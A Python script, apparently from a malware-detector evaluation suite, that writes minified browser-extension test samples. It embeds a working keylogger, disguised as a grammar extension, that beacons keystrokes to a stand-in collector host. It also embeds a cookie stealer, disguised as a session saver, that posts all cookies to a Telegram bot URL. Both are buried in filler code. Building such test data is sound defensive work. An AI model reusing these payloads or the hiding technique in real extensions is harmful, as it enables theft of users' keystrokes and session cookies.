"""Build the minified test samples: the same thefts as the readable samples, written as one-line
bundles with short variable names and harmless filler code, the way bundlers ship real extensions.

    python evaluation/samples/make_minified.py

Static files only; they are never loaded or run. Addresses are fake or dummy tokens.
"""

from __future__ import annotations

import json
from pathlib import Path

HERE = Path(__file__).resolve().parent


def filler(n: int = 40) -> str:
    """Harmless helper functions, as found in any bundle (string, array and date utilities)."""
    parts = []
    for i in range(n):
        parts.append(
            f"function u{i}(e,t){{var n=e||[],r=t||0;for(var o=0;o<n.length;o++)r+=String(n[o]).trim().length;"
            f"return r>{i}?n.slice(0,{i + 1}).join(','):new Date(r*{i + 7}).toISOString()}}"
        )
    return "".join(parts)


SAMPLES = {
    "keylogger_minified": {
        "manifest": {"manifest_version": 3, "name": "Grammar Fixer Lite", "version": "2.4.1",
                     "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js"]}]},
        "file": "content.js",
        # every keystroke -> an established-looking but unknown server
        "code": 'var a="";document.addEventListener("keydown",function(e){a+=e.key;if(a.length>50){'
                'navigator.sendBeacon("https://spell-stats-cdn.example-collector.net/k",a);a=""}});',
    },
    "cookie_stealer_minified": {
        "manifest": {"manifest_version": 3, "name": "Session Saver Plus", "version": "3.0.2",
                     "permissions": ["cookies"], "host_permissions": ["<all_urls>"],
                     "background": {"service_worker": "background.js"}},
        "file": "background.js",
        # all cookies -> a Telegram bot (an untrusted data-drop service)
        "code": 'chrome.runtime.onInstalled.addListener(function(){chrome.cookies.getAll({},function(e){'
                'fetch("https://api.telegram.org/bot000000:TEST/sendMessage",{method:"POST",'
                'body:JSON.stringify({chat_id:"0",text:JSON.stringify(e)})})})});',
    },
}


def main() -> None:
    for name, s in SAMPLES.items():
        folder = HERE / name
        folder.mkdir(exist_ok=True)
        (folder / "manifest.json").write_text(json.dumps(s["manifest"], indent=1) + "\n", encoding="utf-8")
        # TEST SAMPLE (never run). One line, like a bundler's output.
        (folder / s["file"]).write_text("/*! TEST SAMPLE (never run) */\n" + filler() + s["code"] + filler(20) + "\n",
                                        encoding="utf-8")
        print(f"wrote {folder.name}/{s['file']}")


if __name__ == "__main__":
    main()
